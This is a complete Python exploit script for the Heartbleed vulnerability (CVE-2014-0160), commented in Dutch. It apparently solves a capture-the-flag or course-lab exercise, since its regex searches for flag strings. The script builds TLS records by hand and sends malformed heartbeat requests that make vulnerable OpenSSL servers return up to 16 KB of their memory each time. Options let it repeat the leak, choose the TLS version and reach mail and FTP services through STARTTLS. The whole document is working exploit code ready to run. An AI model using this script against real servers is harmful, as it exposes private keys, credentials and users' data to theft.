#!/usr/bin/env python3
"""
heartbleed.py - CVE-2014-0160. Lekt servergeheugen via de TLS heartbeat-extensie.

GEEN externe libs nodig (rauwe sockets, eigen TLS-records).

Gebruik:  python3 heartbleed.py HOST PORT          (bv. cns-test.idlab.uantwerpen.be 50021)
Opties:   --leaks N (aantal heartbeats, default 20), --tls 1.0|1.1|1.2,
          --regex 'cns\\{[^}]*\\}', --hex (toon hexdump), --starttls smtp|imap|ftp|pop3

=== HOE HET WERKT ===
De TLS heartbeat (RFC 6520) laat een peer zeggen: "echo deze payload van N bytes terug".
Een kwetsbare OpenSSL (< 1.0.1g) controleert NIET of je echt N bytes meestuurde.
Stuur je payload_length = 16384 maar 0 bytes payload, dan kopieert de server 16384 bytes
uit zijn eigen geheugen terug -> daar staan sleutels, requests, en hier: de flag.
"""
import socket, struct, sys, re, time, argparse

VER={"1.0":b"\x03\x01","1.1":b"\x03\x02","1.2":b"\x03\x03"}

def client_hello(ver):
    v=VER[ver]
    # ClientHello met heartbeat-extensie (type 0x000f, mode 1)
    body = v + b"\x00"*32 + b"\x00"                      # version, random(32), sessionid len 0
    suites = bytes.fromhex("c014c00a003900380035002f000a00ff")
    body += struct.pack(">H",len(suites))+suites
    body += b"\x01\x00"                                   # compression: null
    exts  = bytes.fromhex("000f000101")                  # heartbeat extension (mode=peer_allowed)
    body += struct.pack(">H",len(exts))+exts
    hs = b"\x01"+struct.pack(">I",len(body))[1:]+body     # handshake: ClientHello(1)
    return b"\x16"+v+struct.pack(">H",len(hs))+hs         # record: handshake(22)

def heartbeat(ver, n=0x4000):
    v=VER[ver]
    # heartbeat-bericht: type=request(1), payload_length=n, (geen echte payload)
    msg=b"\x01"+struct.pack(">H",n)
    return b"\x18"+v+struct.pack(">H",len(msg))+msg       # record: heartbeat(24)

def recv_all(s,n):
    buf=b""
    while len(buf)<n:
        try: d=s.recv(n-len(buf))
        except socket.timeout: break
        if not d: break
        buf+=d
    return buf

def recv_record(s):
    hdr=recv_all(s,5)
    if len(hdr)<5: return None,None,b""
    typ=hdr[0]; ln=struct.unpack(">H",hdr[3:5])[0]
    return typ,hdr[1:3],recv_all(s,ln)

def starttls(s,proto):
    def line(): return s.recv(4096)
    if proto=="smtp":
        line(); s.sendall(b"EHLO test\r\n"); line(); s.sendall(b"STARTTLS\r\n"); line()
    elif proto=="imap":
        line(); s.sendall(b"a STARTTLS\r\n"); line()
    elif proto=="pop3":
        line(); s.sendall(b"STLS\r\n"); line()
    elif proto=="ftp":
        line(); s.sendall(b"AUTH TLS\r\n"); line()

def leak_once(host,port,ver,hb_len,starttls_proto,timeout):
    s=socket.create_connection((host,port),timeout=timeout); s.settimeout(timeout)
    if starttls_proto: starttls(s,starttls_proto)
    s.sendall(client_hello(ver))
    # lees serverrecords tot ServerHelloDone of even stil
    t=time.time()
    while time.time()-t<timeout:
        typ,_,pay=recv_record(s)
        if typ is None: break
        if typ==22 and pay and pay[0]==14: break      # ServerHelloDone
        if typ==21: s.close(); return None             # alert -> niet kwetsbaar/afgewezen
    s.sendall(heartbeat(ver,hb_len))
    typ,_,pay=recv_record(s)
    s.close()
    if typ==24: return pay                              # heartbeat-respons = gelekt geheugen
    return None

def main():
    ap=argparse.ArgumentParser()
    ap.add_argument("host"); ap.add_argument("port",type=int)
    ap.add_argument("--leaks",type=int,default=20)
    ap.add_argument("--tls",default="1.1",choices=list(VER))
    ap.add_argument("--hb-len",type=lambda x:int(x,0),default=0x4000)
    ap.add_argument("--regex",default=r"cns\{[^}]*\}|CTF\{[^}]*\}|flag\{[^}]*\}")
    ap.add_argument("--starttls",choices=["smtp","imap","pop3","ftp"])
    ap.add_argument("--hex",action="store_true")
    ap.add_argument("--timeout",type=float,default=6)
    a=ap.parse_args()
    seen=b""
    for i in range(a.leaks):
        try: mem=leak_once(a.host,a.port,a.tls,a.hb_len,a.starttls,a.timeout)
        except Exception as ex:
            print(f"[{i}] fout: {ex}"); continue
        if not mem:
            print(f"[{i}] geen heartbeat-respons (mogelijk niet kwetsbaar of andere TLS-versie)")
            continue
        print(f"[{i}] gelekt: {len(mem)} bytes")
        seen+=mem
        if a.hex:
            for j in range(0,min(len(mem),256),16):
                chunk=mem[j:j+16]
                print("   %04x  %-48s %s"%(j,chunk.hex(" ")," ".join(chr(c) if 32<=c<127 else "." for c in chunk)))
        m=re.search(a.regex.encode(),seen)
        if m:
            print("\n[+] FLAG:",m.group(0).decode()); return
    print("\n[-] geen flag in de lek; probeer meer --leaks, andere --tls, of grotere --hb-len")

if __name__=="__main__": main()
